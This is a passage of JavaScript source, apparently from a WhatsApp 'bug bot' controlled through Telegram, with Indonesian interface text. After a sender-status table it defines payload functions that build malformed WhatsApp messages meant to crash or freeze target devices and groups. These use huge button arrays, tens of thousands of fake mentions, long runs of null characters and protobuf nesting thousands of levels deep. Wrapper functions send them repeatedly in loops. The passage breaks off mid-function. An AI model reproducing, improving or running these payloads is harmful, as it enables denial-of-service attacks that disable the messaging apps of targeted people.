        ? `<b>⟳ RECONNECT (${Math.min(retryAttempt || 1, MAX_RECONNECT_ATTEMPTS)}/${MAX_RECONNECT_ATTEMPTS})</b>`
        : isConnecting
          ? '<b>⏳ CONNECTING...</b>'
          : isConflict
            ? '<b>⚠ KONFLIK 440 (SESI DOBEL)</b>'
            : '<b>✕ OFFLINE</b>'

    const timeStr = isOnline ? formatShortTime(live?.connectedAt || row.connectedAt) : ''
    const subInfo = isOnline
      ? (timeStr ? `Aktif sejak ${esc(timeStr)}` : 'Koneksi stabil')
      : isConflict
        ? 'Sesi dipakai di server/proses lain'
        : row.lastError
          ? esc(String(row.lastError).slice(0, 48))
          : 'Menunggu koneksi'

    const iconKey = isOnline ? 'online' : (isReconnecting || isConnecting) ? 'retry' : 'offline'

    return `
<tr>
<th>${pe(ctx, iconKey)} #${index + 1}</th>
<td><code>${esc(maskPhone(row.phone))}</code><br>${statusBadge}<br><i>${subInfo}</i></td>
</tr>`.trim()
  }).join('\n')

  const offlineCount = Math.max(0, rows.length - onlineCount - reconnectingCount)
  const fireModeText = onlineCount > 1
    ? `${onlineCount} SENDER NEMBAK SERENTAK`
    : onlineCount === 1
      ? '1 SENDER AKTIF SIAP PAKAI'
      : 'SEMUA SENDER SEDANG OFFLINE'

  return sendRichSafe(ctx, `
<h1>${pe(ctx, 'list')} LIST SENDER (${onlineCount}/${rows.length} ONLINE)</h1>
<p>${pe(ctx, 'rocket')} Mode Eksekusi: <b>${fireModeText}</b></p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctx, 'online')} Online</th><td><b>${onlineCount}</b></td></tr>
<tr><th>${pe(ctx, 'retry')} Reconnecting</th><td><b>${reconnectingCount}</b></td></tr>
<tr><th>${pe(ctx, 'offline')} Offline</th><td><b>${offlineCount}</b></td></tr>
</table>
<hr>
<table bordered striped compact>
<tr><th>Slot</th><th>Nomor &amp; Status Koneksi</th></tr>
${tableRows}
</table>
<details>
<summary>${pe(ctx, 'info')} INFO &amp; KONTROL SENDER</summary>
<p>${pe(ctx, 'pair')} Tambah: <code>${p}addsender 628xxxxxxxxxx</code></p>
<p>${pe(ctx, 'offline')} Hapus: <code>${p}delsender 628xxxxxxxxxx</code></p>
<p>${pe(ctx, 'retry')} Auto Reconnect <b>${MAX_RECONNECT_ATTEMPTS}x</b> • Putus permanen / gagal ${MAX_RECONNECT_ATTEMPTS}x = auto delete session.</p>
</details>
${richFooter(ctx)}`, {
    title: `List Sender (${onlineCount}/${rows.length} Online)`,
    description: fireModeText
  })
}


// ============================================================
// PAYLOAD FUNCTIONS
// ============================================================
async function delayinvis(sock, target) {
  let attributions = Array.from({ length: 200900 }, () => ({ type: 1 }))
  let BULLZ = {
    url: "https://mmg.whatsapp.net/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0&mms3=true",
    mimetype: "image/jpeg",
    caption: "Denss\n",
    fileSha256: "UXAnqE96XbhJlQygSerag2w5bciGYC64Efc0WOKqliM=",
    fileLength: "0",
    height: 999,
    width: 999,
    mediaKey: "9mFMlLURejQjclsJGUOKPQoncF+TV/YgJVVHZjbhyu8=",
    fileEncSha256: "TWduFNUwLQ4uzTqCUexEr4bpZzdQBHVGPjndvnuiq6g=",
    directPath: "/o1/v/t24/f2/m239/AQPIIZjK4-SGNj_q-t7JycEFP7AeMU8Hdn2iTYVU3anoB9x042PAzsryyTMP2qluf4BX3O3wjU4uswCab9ChlBR-GrjCNDKL0Wo09WIg9w?ccb=9-4&oh=01_Q5Aa5QG3bhjIBdl8rVtK_Deok3IGxElZF_Qg89B-4Wuhy27uTQ&oe=6AB64F32&_nc_sid=e6ed6c",
    mediaKeyTimestamp: "1787748957",
    jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIADwAIQMBIgACEQEDEQH/xAAvAAADAQEBAQAAAAAAAAAAAAAABAUDAgYBAQADAQAAAAAAAAAAAAAAAAAAAQID/9oACAEBAAE/AOQ7DMVA6AEoQs3jX3JlrWqvbFY78vc7mo2K7ny1kHfwZho31HO32CzJvobmm4tCCvkatz0/gJU2XZsq0ShjWfJYeocdiwb7dx0rGMGRutT6Fz35Jh0pp0MfEqsY7+BLUrpoLFYuZj20rW3U50/tMwFyEBs+yG0WMAx0syKMh/6V7mRjWY7acTyWf7KjevpDHUrqyrm8amCuxaV/aB7zJXJ8urfWZwf8JjBnbXxKuFOh8tOexM1WYckPc8t8odlPRi32Cwd9blhJp94jsa+z/H//xAAdEQACAQUBAQAAAAAAAAAAAAAAARECAxIhYRMy/9oACAECAQE/ACYMh1EuoyK7L+pRbU6lHn1FxNzsp05M+I//xAAcEQACAgIDAAAAAAAAAAAAAAAAEQIRECESE4H/2gAIAQMBAT8A1QjpmJUUk0ekZKtknhT3xHj/2Q==",
    scansSidecar: "IXAF6oCitMt+vwhZ6nxXdon1Jo/V+Kg6J1vO7oBlkhMvjDVjLDHlKg==",
    scanLengths: [99999999999, 99999999999, 99999999999],
    midQualityFileSha256: "nQvIXHp6w1FNdkLFsnrpEkDjVKQVT0TEAQdp9139Cco=",
    contextInfo: {
      forwardingScore: 4,
      isForwarded: true,
      forwardOrigin: 4,
      statusAttributionType: 2,
      statusAttributions: attributions
    }
  }

  const metaNode = {
    tag: "meta", attrs: {},
    content: [{ tag: "mentioned_users", attrs: {},
      content: [{ tag: "to", attrs: { jid: target }, content: undefined }]
    }]
  }
  const statusJidList = [target]
  const additionalNodes = [metaNode]

  try {
    await yieldEventLoop()
    const album = await relayWithGuard(sock, "status@broadcast", {
      albumMessage: { expectedImageCount: 199999999, expectedVideoCount: -199999999 }
    }, { statusJidList, additionalNodes })

    for (let i = 0; i < 50; i++) {
      if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
      await relayWithGuard(sock, "status@broadcast", {
        imageMessage: BULLZ,
        messageContextInfo: { messageAssociation: { associationType: 1, parentMessageKey: album.key } }
      }, { statusJidList, additionalNodes })
      if (i < 49) await sleep(1000)
    }
  } finally {
    attributions = null
    BULLZ = null
  }
}

async function StcStuck(sock, target) {
  let shadowMentions = [
    "131338822@s.whatsapp.net",
    ...Array.from({ length: 1900 }, () =>
      "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
    ),
  ]
  let lightMentions = [
    "0@s.whatsapp.net",
    ...Array.from({ length: 1900 }, () =>
      "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
    ),
  ]

  let shadow = {
    stickerPackMessage: {
      stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
      name: "#Sh4dow - Executor" + "ꦾ".repeat(40000),
      publisher: "ꦽ".repeat(20000),
      stickers: [],
      fileLength: 12260,
      fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
      fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
      mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
      directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
      height: 9999,
      width: 9999,
      mediaKeyTimestamp: "1747502082",
      isAnimated: false,
      isAvatar: false,
      isAiSticker: false,
      isLottie: false,
      emojis: ["🐉", "👾", "🩸", "♻️"],
      contextInfo: {
        mentionedJid: shadowMentions,
        remoteJid: "X",
        participant: target,
        stanzaId: "1234567890ABCDEF",
        quotedMessage: {
          paymentInviteMessage: {
            serviceType: 3,
            expiryTimestamp: Date.now() + 1814400000,
          },
        },
      },
      packDescription: "",
      trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
      thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
      thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
      thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
      thumbnailHeight: 252,
      thumbnailWidth: 252,
      imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
      stickerPackSize: "3680054",
      stickerPackOrigin: "USER_CREATED",
    },
  }

  let light = {
    stickerMessage: {
      url: "https://mmg.whatsapp.net/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c&mms3=true",
      fileSha256: "mtc9ZjQDjIBETj76yZe6ZdsS6fGYL+5L7a/SS6YjJGs=",
      fileEncSha256: "tvK/hsfLhjWW7T6BkBJZKbNLlKGjxy6M6tIZJaUTXo8=",
      mediaKey: "ml2maI4gu55xBZrd1RfkVYZbL424l0WPeXWtQ/cYrLc=",
      mimetype: "image/webp",
      height: 9999,
      width: 9999,
      directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c",
      fileLength: 12260,
      mediaKeyTimestamp: "1743832131",
      isAnimated: false,
      stickerSentTs: "X",
      isAvatar: false,
      isAiSticker: false,
      isLottie: false,
      contextInfo: {
        mentionedJid: lightMentions,
        stanzaId: "1234567890ABCDEF",
        quotedMessage: {
          paymentInviteMessage: {
            serviceType: 3,
            expiryTimestamp: Date.now() + 1814400000,
          },
        },
      },
    },
  }

  const relayOpts = {
    statusJidList: [target],
    additionalNodes: [{
      tag: "meta",
      attrs: {},
      content: [{
        tag: "mentioned_users",
        attrs: {},
        content: [{ tag: "to", attrs: { jid: target } }],
      }],
    }],
  }

  try {
    if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
    await relayWithGuard(sock, "status@broadcast", light, relayOpts)
    if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
    await relayWithGuard(sock, "status@broadcast", shadow, relayOpts)
  } finally {
    shadowMentions = null
    lightMentions = null
    shadow = null
    light = null
  }
}

async function freezeXdelayGC(sock, groupJid, sharedBuffers = null) {
  let ownButtons = null
  let ownElements = null

  const buttons = sharedBuffers?.buttons || (ownButtons = Array.from({ length: 500000 }, () => ({})))
  const urlTrackingMapElements = sharedBuffers?.urlTrackingMapElements || (ownElements = Array.from({ length: 500000 }, () => ({
    "\u0000": "Grettles"
  })))

  try {
    await yieldEventLoop()
    const msg = {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: {
              text: "XX"
            },
            nativeFlowMessage: {
              buttons
            }
          }
        }
      }
    }

    await relayWithGuard(sock, groupJid, msg, {
      participant: true,
    })

    await yieldEventLoop()
    await relayWithGuard(sock, "status@broadcast", {
      interactiveResponseMessage: {
        body: {
          text: "Click Here",
          format: "DEFAULT"
        },
        nativeFlowResponseMessage: {
          name: "call_permission_request",
          paramsJson: "FORM_SCREEN",
          version: 3
        },
        contextInfo: {
          remoteJid: Math.random().toString(36) + "CALL_ACCESS",
          isForwarded: true,
          forwardingScore: 999,
          urlTrackingMap: {
            urlTrackingMapElements
          }
        }
      }
    }, {
      participant: true,
      statusJidList: [groupJid],
      additionalNodes: [
        {
          tag: "meta",
          attrs: { status_setting: "contacts" },
          content: [
            {
              tag: "mentioned_users",
              attrs: {},
              content: [
                {
                  tag: "to",
                  attrs: { jid: groupJid },
                  content: []
                }
              ]
            }
          ]
        }
      ]
    })
  } finally {
    ownButtons = null
    ownElements = null
  }
}

async function VnXDelayTagSw(sock, target) {
  let buttons = Array.from({ length: 500550 }, () => ({}))
  const statusJidList = [target]
  const additionalNodes = [
    {
      tag: "meta",
      attrs: {},
      content: [{
        tag: "mentioned_users",
        attrs: {},
        content: [{
          tag: "to",
          attrs: { jid: target }
        }]
      }]
    }
  ]

  try {
    for (let z = 0; z < 70; z++) {
      if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')

      await relayWithGuard(sock, "status@broadcast", {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              body: {
                text: "Meymell Ajaa"
              },
              nativeFlowMessage: {
                buttons
              }
            }
          }
        }
      }, {
        statusJidList,
        additionalNodes
      })

      if (z < 69) await sleep(35)
    }
  } finally {
    buttons = null
  }
}

async function FreezeInvisiblemrl(sock, groupJid) {
  let payload = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          header: {
            hasMediaAttachment: true,
            imageMessage: {
              url: "https://mmg.whatsapp.net/o1/v/t24/f2/m234/AQPVo-gJAQ8KXDdCf_zt-yygpiOH41VCYtO8okCr7667QSlG93CoPc3CZuuCAEYC4sGwR7EmeoEFtU17ACt_3Ul0IifWRzixg3LG7KQ5Yw?ccb=9-4&oh=01_Q5Aa5wFDRvwSEkRhBwHRjIaRK7vIhl26JHBgWWillVpU3bqmRg&oe=6AEA147F&_nc_sid=e6ed6c&mms3=true",
              mimetype: "image/jpeg",
              caption: "X",
              fileSha256: "O3QYNylVnODT4/7rmSUoP+BICqcKwP6D2MUyX86pqho=",
              fileLength: "128399",
              height: 3840,
              width: 3840,
              mediaKey: "n80Ce+Y1NEAJPURD/aemD45gWVcXWkYF2yFWKgJo4zM=",
              fileEncSha256: "s48rcNN+R9Tf3CwywiBdepUBW0ggQOtGkOa6JMd1Jb0=",
              directPath: "/o1/v/t24/f2/m234/AQPVo-gJAQ8KXDdCf_zt-yygpiOH41VCYtO8okCr7667QSlG93CoPc3CZuuCAEYC4sGwR7EmeoEFtU17ACt_3Ul0IifWRzixg3LG7KQ5Yw?ccb=9-4&oh=01_Q5Aa5wFDRvwSEkRhBwHRjIaRK7vIhl26JHBgWWillVpU3bqmRg&oe=6AEA147F&_nc_sid=e6ed6c",
              mediaKeyTimestamp: "1791136413",
              jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgASAMBIgACEQEDEQH/xAAwAAACAwEBAAAAAAAAAAAAAAAABAIDBQEGAQADAQEAAAAAAAAAAAAAAAABAgMABP/aAAwDAQACEAMQAAAAxyt7o2dO5iRbxfRZsqZLnL7LITAZuKeglWtbqOGjNOaMzNFjGoiMUtJG/ogpqIkG18Sdi5VltZzUROiMG2VEYHcObMv4zy57Pb65sKDohZaHPbJVBGneGzjYGlQD83//xAAjEAACAgIDAAMAAwEAAAAAAAABAgADBBESITETIkEFI1FS/9oACAEBAAE/AKFVjp/2W44R9AxgAdCUY73OFWH+H1VsONy6lqmKmalFQcgEzKoSlRpoh8Eqx2ubQPcuxzW5BlH9a70SSYc1iBWiTKQtowUMSNCWVNSq/wCxi9h7JlSLb1vTStL6HB0epbSLkFxMepErVtwNQ6ByD9Y3C9PkA0omNZjqPuI2KMn7jyWpTjL0NvKVDEaMof40JtGwBLTzI++kaWPdy4KdpE6p0AdygaB+TZWBqQzBj0fJjZTCwoG6mWVJJJ3Ex7eetSpWClSdxy9doJG13MS2h7eLIAZlZGOhKFJdksEZB4YmO9tfNTMcPTstoyzI7O1EW+wgDl5EJC8iZcwvIA98EuobFas7llhsUd7lON84G16BmSgqr5VdRduAfyWjvzqBSzCXI9VYH/UxaXNoYjoTMvNjcSNalY2QA0xskIxqK9TJHMFRELbAEtNV1YTpWEFCJpzMu7m6iWXLVSmvSOpba5s2YLT8imM2nVyJfdpVZR0Zg/AXYsPJk8XYlZU7bAYbEvGNWOZAJ/BLbCVLN++R15gFYadcDDdWQRKLE4cSOSyumoqWqlxWkb1P/8QAHBEBAAMBAQADAAAAAAAAAAAAAQACESExEiJB/9oACAECAQE/ADEyX2oyt7NgSFgTZa1djZq8Z810ZRx3rk23sKb6LGtGW7VCU2uE8t9vJ0lkKcljMrsOWJdG1cJoRcI+bP2UsikOz//EAB0RAQACAgMBAQAAAAAAAAAAAAEAAhExEiFBA1H/2gAIAQMBAT8A8lQsxoYU2Qo7mLW1WVqNMtYgYQiBv2D5WWvx6EnzUhXFuWZapfJ+agcdbi5dwzmKBC3U/ZwZ8uzuPd2suFMBEGlbY7l7PKf/2Q==",
              contextInfo: {
                pairedMediaType: "NOT_PAIRED_MEDIA",
                mediaDomainInfo: {
                  mediaKeyDomain: "MEDIA_KEY_DOMAIN_E2EE",
                  e2EeMediaKey: "n80Ce+Y1NEAJPURD/aemD45gWVcXWkYF2yFWKgJo4zM="
                }
              }
            }
          },
          body: {
            text: "🥀"
          },
          nativeFlowMessage: {
            messageParamsJson: ""
          },
          bloksWidget: {
            uuid: "",
            data: "",
            type: "",
            fallback: "X" + "\u0000".repeat(250000)
          },
          contextInfo: {
            nonJidMentions: 9999
          }
        }
      }
    }
  }

  try {
    if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
    await yieldEventLoop()
    await relayWithGuard(sock, groupJid, payload, {
      lockUps: groupJid
    })
  } finally {
    payload = null
  }
}

async function pedrindhofcinviskd(sock, target) {
  const { proto } = await loadBaileys()
  const IMG = {
    url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c&mms3=true",
    directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c",
    mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
    fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
    fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
    fileLength: 20010,
    mediaKeyTimestamp: "1785637793",
    mimetype: "image/jpeg",
    height: 1600,
    width: 1200,
    jpegThumbnail: ""
  }

  const TAGS = [
    [0xBA, 0x03],
    [0xD2, 0x04],
    [0xAA, 0x02],
  ]

  const encodeVarint = function(n) {
    const buf = []
    while (n >= 0x80) {
      buf.push((n & 0x7f) | 0x80)
      n >>>= 7
    }
    buf.push(n)
    return Buffer.from(buf)
  }

  const wrapLd = function(tag, data) {
    return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data])
  }

  let basePayload = proto.Message.encode(
    proto.Message.fromObject({ imageMessage: IMG })
  ).finish()

  const inflate = function(tag, depth) {
    let buf = basePayload
    const innerTag = Buffer.from([0x0A])
    const outerTag = Buffer.from(tag)
    for (let i = 0; i < depth; i++) {
      buf = wrapLd(outerTag, wrapLd(innerTag, buf))
    }
    return buf
  }

  const resolveJid = function(raw) {
    const s = String(raw || '').trim()
    if (s.includes('@')) return s
    return s.replace(/\D/g, '') + '@s.whatsapp.net'
  }

  const jids = (Array.isArray(target) ? target : [target])
    .map(resolveJid)
    .filter(function(j) { return j.length > 15 })

  if (!jids.length) throw new Error('jmk: target tidak valid')

  const MAX_BATCH = 5
  const DELAY_MS = 5000
  let totalSent = 0

  try {
    for (let offset = 0; offset < jids.length; offset += MAX_BATCH) {
      if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')

      const chunk = jids.slice(offset, offset + MAX_BATCH)
      const isFirst = offset === 0

      if (!isFirst) {
        await sleep(DELAY_MS)
        if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
      }

      const idx = Math.floor(offset / MAX_BATCH) + 1
      const suffix = idx > 1 ? ('-' + idx) : ''
      const msgId = 'JMK' + Date.now().toString(36).toUpperCase() + suffix
      const additionalNodes = [{
        tag: 'meta',
        attrs: {},
        content: [{
          tag: 'mentioned_users',
          attrs: {},
          content: chunk.map(function(jid) {
            return { tag: 'to', attrs: { jid }, content: [] }
          })
        }]
      }]

      for (let ti = 0; ti < TAGS.length; ti++) {
        if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')

        const tag = TAGS[ti]
        let payload = null

        for (let depth = 5000; depth >= 2000 && !payload; depth -= 400) {
          try {
            let rawBytes = inflate(tag, depth)
            const decoded = proto.Message.decode(rawBytes)
            rawBytes = null
            proto.Message.encode(decoded).finish()
            payload = decoded
          } catch {}
        }

        if (!payload) continue

        await yieldEventLoop()
        await relayWithGuard(sock, 'status@broadcast', payload, {
          messageId: msgId,
          statusJidList: chunk,
          additionalNodes
        })

        payload = null
        totalSent++
      }
    }
  } finally {
    basePayload = null
  }

  if (!totalSent) throw new Error('jmk: gagal')
}
const pedrindhofcinvis = pedrindhofcinviskd

async function ioscrashbmydh(sock, target) {
  const quantia = 500
  const tempo = 100

  const jidList = Array.isArray(target) ? target : [target]
  let success = 0
  let fail = 0

  console.log(`[XIOS] Starting — sending ${quantia} messages to ${jidList.join(', ')} (interval ${tempo}ms)`)

  let payload = {
    botForwardedMessage: {
      message: {
        richResponseMessage: {
          messageType: 1,
          unifiedResponse: {
            data: Buffer.from(
              JSON.stringify({
                __typename: 'GenAIUnifiedResponse',
                response_id: 'Godline',
                sections: [
                  {
                    __typename: 'GenAIUnifiedResponseSection',
                    view_model: Array.from({ length: 5 }, () => ({})),
                  },
                ],
              })
            ).toString('base64'),
          },
          contextInfo: {
            forwardingScore: 1,
            isForwarded: true,
            forwardOrigin: 4,
            forwardedAiBotMessageInfo: {
              botJid: '0@bot',
            },
          },
        },
      },
    },
  }

  let options = {
    statusJidList: jidList,
    additionalNodes: [
      {
        tag: 'meta',
        attrs: {},
        content: [
          {
            tag: 'mentioned_users',
            attrs: {},
            content: jidList.map((x) => ({
              tag: 'to',
              attrs: { jid: x },
            })),
          },
        ],
      },
    ],
  }

  try {
    for (let i = 0; i < quantia; i++) {
      if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')

      try {
        await relayWithGuard(sock, 'status@broadcast', payload, options)
        success++
        console.log(`[XIOS ${i + 1}/${quantia}] success (${success} | ${fail})`)
      } catch (err) {
        if (err?.message === 'PROSES_DIRISET') throw err
        if (err?.code === 'SOCK_OFFLINE' || err?.code === 'NO_SOCK') throw err
        fail++
        console.log(`[XIOS ${i + 1}/${quantia}] failed: ${err?.message || err} (${success} | ${fail})`)
      }

      if (i % 10 === 9) await yieldEventLoop()

      if (i < quantia - 1) {
        await sleep(tempo, sock)
        if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
      }
    }

    console.log(`[XIOS] Complete! ${success} | ${fail} -> ${jidList.join(', ')}`)
  } finally {
    payload = null
    options = null
  }
}

async function DileyMurbugXBXZ(sock, target) {
  [][[].length] = "0@s.whatsapp.net";
  let stickerMessage = {
    "viewOnceMessage": {
      "message": {
        "stickerMessage": {
          "url": "https://mmg.whatsapp.net/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0&mms3=true",
          "fileSha256": "xUfVNM3gqu9GqZeLW3wsqa2ca5mT9qkPXvd7EGkg9n4=",
          "fileEncSha256": "zTi/rb6CHQOXI7Pa2E8fUwHv+64hay8mGT1xRGkh98s=",
          "mediaKey": "nHJvqFR5n26nsRiXaRVxxPZY54l0BDXAOGvIPrfwo9k=",
          "mimetype": "image/webp",
          "directPath": "/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0",
          "fileLength": {
            "low": 1,
            "high": 0,
            "unsigned": true
          },
          "mediaKeyTimestamp": {
            "low": 1746112211,
            "high": 0,
            "unsigned": false
          },
          "firstFrameLength": 19904,
          "firstFrameSidecar": "KN4kQ5pyABRAgA==",
          "isAnimated": true,
          "contextInfo": {
            "mentionedJid": [...Array.from({
              "length": 40000
            }, function () {
              return "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net";
            })],
            "groupMentions": [],
            "entryPointConversionSource": "non_contact",
            "entryPointConversionApp": "whatsapp",
            "entryPointConversionDelaySeconds": 467593
          },
          "stickerSentTs": {
            "low": -1939477883,
            "high": 406,
            "unsigned": false
          },
          "isAvatar": false,
          "isAiSticker": false,
          "isLottie": false
        }
      }
    }
  };
  await yieldEventLoop();
  let message = generateWAMessageFromContent(target, stickerMessage, {});
  await yieldEventLoop();
  try {
    await relayWithGuard(sock, "status@broadcast", message.message, {
      "messageId": message.key.id,
      "statusJidList": [target],
      "additionalNodes": [{
        "tag": "meta",
        "attrs": {},
        "content": [{
          "tag": "mentioned_users",
          "attrs": {},
          "content": [{
            "tag": "to",
            "attrs": {
              "jid": target
            },
            "content": undefined
          }]
        }]
      }]
    });
  } finally {
    if (stickerMessage?.viewOnceMessage?.message?.stickerMessage?.contextInfo) {
      stickerMessage.viewOnceMessage.message.stickerMessage.contextInfo.mentionedJid = null
    }
    stickerMessage = null
    message = null
  }
}

// ============================================================
// FUNCTION EKSEKUSI PER FITUR (BERDIRI SENDIRI SATU PER SATU)
// ============================================================

// --- ANDROID ONLY ---
async function xynerx(sock, target) {
  if (!sock) throw new Error('SOCK_TIDAK_DITEMUKAN')
  await loadBaileys()

  return runWithSockJob(sock, target, async () => {
    const amount = 30
    let sent = 0
    let lastErr = null

    try {
      for (let i = 0; i < amount; i++) {
        if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')

        try {
          await DileyMurbugXBXZ(sock, target)
          sent++
          console.log(`[WA XYNERX] SEND ${i + 1}/${amount} SUCCESS`)
        } catch (err) {
          if (err?.message === 'PROSES_DIRISET' || isFatalSocketError(err)) throw err
          lastErr = err
          console.warn(`[WA XYNERX] SEND ${i + 1}/${amount} SKIP (${err?.message || err})`)
        }

        if (i < amount - 1) {
          await sleep(1000, sock)
          if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
        }
      }
      if (!sent) throw lastErr || new Error('XYNERX_GAGAL_KIRIM')
    } finally {
      try { global.gc?.() } catch {}
    }
  })
}

async function xoya(sock, target) {
  if (!sock) throw new Error('SOCK_TIDAK_DITEMUKAN')
  await loadBaileys()

  return runWithSockJob(sock, target, async () => {
    const amount = 60
    let sent = 0
    let lastErr = null

    try {
      for (let i = 0; i < amount; i++) {
        if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')

        try {
          await DileyMurbugXBXZ(sock, target)
          sent++
          console.log(`[WA XOYA] SEND ${i + 1}/${amount} SUCCESS`)
        } catch (err) {
          if (err?.message === 'PROSES_DIRISET' || isFatalSocketError(err)) throw err
          lastErr = err
          console.warn(`[WA XOYA] SEND ${i + 1}/${amount} SKIP (${err?.message || err})`)
        }

        if (i < amount - 1) {
          await sleep(700, sock)
          if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
        }
      }
      if (!sent) throw lastErr || new Error('XOYA_GAGAL_KIRIM')
    } finally {
      try { global.gc?.() } catch {}
    }
  })
}

async function xzeus(sock, target) {
  if (!sock) throw new Error('SOCK_TIDAK_DITEMUKAN')
  await loadBaileys()

  return runWithSockJob(sock, target, async () => {
    const amount = 60
    let sent = 0
    let lastErr = null

    try {
      for (let i = 0; i < amount; i++) {
        if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')

        try {
          await DileyMurbugXBXZ(sock, target)
          if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
          await StcStuck(sock, target)
          sent++
          console.log(`[WA XZEUS] SEND ${i + 1}/${amount} SUCCESS`)
        } catch (err) {
          if (err?.message === 'PROSES_DIRISET' || isFatalSocketError(err)) throw err
          lastErr = err
          console.warn(`[WA XZEUS] SEND ${i + 1}/${amount} SKIP (${err?.message || err})`)
        }

        if (i < amount - 1) {
          await sleep(700, sock)
          if (isSockAborted(sock)) throw new Error('PROSES_DIRISET')
        }
      }
